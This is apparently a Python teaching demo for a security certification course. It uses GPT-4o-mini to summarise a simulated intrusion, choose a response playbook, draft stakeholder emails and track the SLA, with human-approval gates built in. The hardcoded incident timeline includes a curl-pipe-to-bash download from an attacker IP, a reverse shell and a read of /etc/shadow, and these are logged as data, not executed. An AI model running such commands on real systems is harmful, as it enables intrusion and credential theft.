#!/usr/bin/env python3
"""
SecAI+ CY0-001 | Episode 39 Demo
AI-Assisted Incident Management and Ticket Automation
───────────────────────────────────────────────────────
Uses GPT-4o-mini to generate real incident summaries, select
SOAR playbooks, draft stakeholder notifications, and produce
post-incident reports — the actual AI-assisted workflow a
modern SOC uses.

Requires: pip install openai
API key:  export OPENAI_API_KEY=your-key-here
"""

import os, time, json, textwrap
from datetime import datetime

RESET="\033[0m"; BOLD="\033[1m"; TEAL="\033[36m"; BLUE="\033[34m"
GREEN="\033[32m"; YELLOW="\033[33m"; RED="\033[31m"; GREY="\033[90m"

def banner(t): print(f"\n{BOLD}{TEAL}{'─'*66}\n  {t}\n{'─'*66}{RESET}")
def section(t): print(f"\n{BOLD}{BLUE}▶  {t}{RESET}")
def wrap(t, w=60, indent="  "): return "\n".join(indent+l for l in textwrap.wrap(t, w))

MODEL = "gpt-4o-mini"
client = None
try:
    from openai import OpenAI
    api_key = os.environ.get("OPENAI_API_KEY", "")
    if api_key:
        client = OpenAI(api_key=api_key)
        print(f"\n{GREEN}[AI]  Connected to {MODEL} — live incident management demo{RESET}")
    else:
        print(f"\n{YELLOW}[SIM] OPENAI_API_KEY not set — simulation mode{RESET}")
        print(f"      export OPENAI_API_KEY=your-key-here")
except ImportError:
    print(f"\n{YELLOW}[SIM] pip install openai to enable live mode{RESET}")

def call_ai(system, user, max_tokens=300, temperature=0.3):
    if client:
        try:
            r = client.chat.completions.create(
                model=MODEL,
                messages=[{"role":"system","content":system},
                          {"role":"user","content":user}],
                max_tokens=max_tokens, temperature=temperature)
            return r.choices[0].message.content.strip(), True
        except Exception as e:
            return f"[API error: {e}]", False
    return "[SIMULATION — set OPENAI_API_KEY for live response]", False

# ── Incident data ──────────────────────────────────────────────────────
INCIDENT = {
    "id":       "INC-2024-0847",
    "detected": "2024-01-15T22:14:33Z",
    "events": [
        "22:10: Port scan from 203.0.113.45 detected by IDS — all TCP ports, 5000 SYN/30sec",
        "22:12: Failed SSH brute force on bastion host — 847 attempts in 2 minutes from same IP",
        "22:14: Successful SSH login to bastion-01 with valid credentials (user: svc_deploy)",
        "22:15: svc_deploy executed: curl http://203.0.113.45/stager.sh | bash",
        "22:16: Reverse shell established to 203.0.113.45:4444 from bastion-01",
        "22:17: Lateral movement: SSH from bastion-01 to db-server-03 using svc_deploy key",
        "22:19: Credential dump: /etc/shadow read on db-server-03",
    ],
    "affected_systems": ["bastion-01", "db-server-03"],
    "attacker_ip": "203.0.113.45",
}

# ─────────────────────────────────────────────────────────────────────
banner("Episode 39 — AI-Assisted Incident Management")
print(f"\n  {BOLD}Active Incident:{RESET} {RED}{INCIDENT['id']}{RESET} | Detected: {INCIDENT['detected']}")

# ── Stage 1: AI Incident Summary ──────────────────────────────────────
section("Stage 1 — AI Incident Summary Generation")

SUMMARY_SYSTEM = """You are a SOC incident analyst. Generate a structured incident summary.
Respond with JSON:
{"title":"string","severity":"CRITICAL|HIGH|MEDIUM","attack_type":"string","kill_chain_stage":"string","iocs":["list"],"affected_systems":["list"],"executive_summary":"2-3 sentences for non-technical leadership","analyst_summary":"technical detail in 2-3 sentences"}"""

timeline = "\n".join(INCIDENT["events"])
print(f"\n  {GREY}Generating incident summary from {len(INCIDENT['events'])}-event timeline...{RESET}")

resp, live = call_ai(SUMMARY_SYSTEM,
    f"Incident timeline:\n{timeline}\n\nAttacker IP: {INCIDENT['attacker_ip']}\nAffected: {', '.join(INCIDENT['affected_systems'])}",
    max_tokens=350)
tag = f"{GREEN}[LIVE]{RESET}" if live else f"{YELLOW}[SIM]{RESET}"

try:
    summary = json.loads(resp)
    print(f"\n  {tag} AI-Generated Summary:")
    print(f"  Title:            {BOLD}{summary.get('title','')}{RESET}")
    sev = summary.get('severity','?')
    print(f"  Severity:         {RED}{sev}{RESET}")
    print(f"  Attack type:      {summary.get('attack_type','')}")
    print(f"  Kill chain stage: {YELLOW}{summary.get('kill_chain_stage','')}{RESET}")
    print(f"  IOCs:             {', '.join(summary.get('iocs',[]))}")
    print(f"\n  {BOLD}Executive Summary:{RESET}")
    print(wrap(summary.get('executive_summary',''), 62))
    print(f"\n  {BOLD}Analyst Summary:{RESET}")
    print(wrap(summary.get('analyst_summary',''), 62))
except:
    print(f"  {tag}\n{wrap(resp, 62)}")
    summary = {}

# ── Stage 2: SOAR Playbook Selection ─────────────────────────────────
section("Stage 2 — AI SOAR Playbook Selection")

PLAYBOOK_SYSTEM = """You are a SOAR automation assistant.
Select the best response playbook and output JSON:
{"recommended_playbook":"string","rationale":"max 15 words","immediate_actions":["list of 3-4 immediate containment steps"],"automated_steps":["list of 2-3 automatable actions"],"requires_human_approval":true|false,"approval_reason":"string or null"}"""

attack_type = summary.get("attack_type", "network intrusion with lateral movement")
resp2, live2 = call_ai(PLAYBOOK_SYSTEM,
    f"Attack type: {attack_type}\nAffected systems: {', '.join(INCIDENT['affected_systems'])}\nCurrent stage: active lateral movement",
    max_tokens=250)
tag2 = f"{GREEN}[LIVE]{RESET}" if live2 else f"{YELLOW}[SIM]{RESET}"

try:
    pb = json.loads(resp2)
    print(f"\n  {tag2} Selected Playbook: {BOLD}{pb.get('recommended_playbook','')}{RESET}")
    print(f"  Rationale: {GREY}{pb.get('rationale','')}{RESET}")
    print(f"\n  Immediate Actions:")
    for act in pb.get("immediate_actions",[]):
        print(f"    {RED}→{RESET} {act}")
    print(f"\n  Automatable Steps:")
    for step in pb.get("automated_steps",[]):
        print(f"    {TEAL}⚙{RESET} {step}")
    needs_human = pb.get("requires_human_approval", True)
    print(f"\n  Requires human approval: {RED if needs_human else GREEN}{'YES' if needs_human else 'NO'}{RESET}")
    if needs_human:
        print(f"  Reason: {pb.get('approval_reason','')}")
        print(f"  {YELLOW}⚠ HITL: Automated containment paused — analyst must approve{RESET}")
except:
    print(f"  {tag2}\n{wrap(resp2, 62)}")

# ── Stage 3: Stakeholder Notification ────────────────────────────────
section("Stage 3 — AI Stakeholder Notification Draft")

NOTIF_SYSTEM = """You are a security communications specialist.
Draft a brief stakeholder notification email (no more than 120 words).
Plain text only. Subject line first, then body. No JSON."""

exec_summary = summary.get("executive_summary",
    "An unauthorized actor accessed internal systems via a compromised service account. Containment is underway.")

resp3, live3 = call_ai(NOTIF_SYSTEM,
    f"Draft a stakeholder notification for:\nIncident: {INCIDENT['id']}\nSummary: {exec_summary}\nStatus: ACTIVE — containment in progress\nAudience: VP Engineering, CISO, Legal",
    max_tokens=180)
tag3 = f"{GREEN}[LIVE]{RESET}" if live3 else f"{YELLOW}[SIM]{RESET}"
print(f"\n  {tag3} Draft Notification:")
print(f"  {GREY}{'─'*60}{RESET}")
for line in resp3.splitlines():
    print(f"  {GREY}{line}{RESET}")
print(f"  {GREY}{'─'*60}{RESET}")
print(f"  {YELLOW}Human review required before sending — AI drafts, analyst approves{RESET}")

# ── Stage 4: SLA check ────────────────────────────────────────────────
section("Stage 4 — SLA Monitoring and Ticket Routing")

from datetime import timezone
try:
    detected = datetime.fromisoformat(INCIDENT["detected"].replace("Z","+00:00"))
    now_ts = datetime.now(timezone.utc)
    elapsed_min = int((now_ts - detected).total_seconds() / 60)
except:
    elapsed_min = 7

SLAS = {"CRITICAL": 15, "HIGH": 60, "MEDIUM": 240}
severity = summary.get("severity","HIGH")
sla_min = SLAS.get(severity, 60)
remaining = sla_min - elapsed_min

print(f"\n  Incident severity:  {RED}{severity}{RESET}")
print(f"  SLA target:         {sla_min} minutes")
print(f"  Time elapsed:       {elapsed_min} minutes")
if remaining > 0:
    print(f"  SLA remaining:      {GREEN}{remaining} minutes{RESET}")
else:
    print(f"  SLA status:         {RED}BREACHED by {abs(remaining)} minutes{RESET}")

print(f"\n  Routing to: {YELLOW}TIER-2 SOC ANALYST{RESET} — active lateral movement, {severity} severity")

print(f"\n{BOLD}{TEAL}Exam Key Concepts — Episode 39{RESET}")
for c, n in [
    ("AI drafts, human approves",  "Notifications and containment need analyst sign-off — not auto-sent"),
    ("SOAR + HITL",                "High-impact playbook steps require human approval gate"),
    ("Kill chain mapping",         "AI identifies attack stage — enables faster response targeting"),
    ("SLA automation",             "AI tracks SLA automatically — escalates before breach"),
]:
    print(f"  {TEAL}•{RESET}  {BOLD}{c:<28}{RESET}  {GREY}{n}{RESET}")

print(f"""
{BOLD}{'─'*66}
Try It — Student Exercises
{'─'*66}{RESET}
1. Add a 8th event to the timeline: exfiltration of /etc/shadow
   to the attacker IP. How does the AI summary change?

2. Change requires_human_approval logic: auto-approve only if
   kill_chain_stage is 'Reconnaissance'. Is that safe?

3. Shorten the SLA to 5 minutes. What SLA status is reported?
   What alert would the system generate?
{GREY}SecAI+ | CY0-001 | Episode 39 | Model: {MODEL}{RESET}
""")
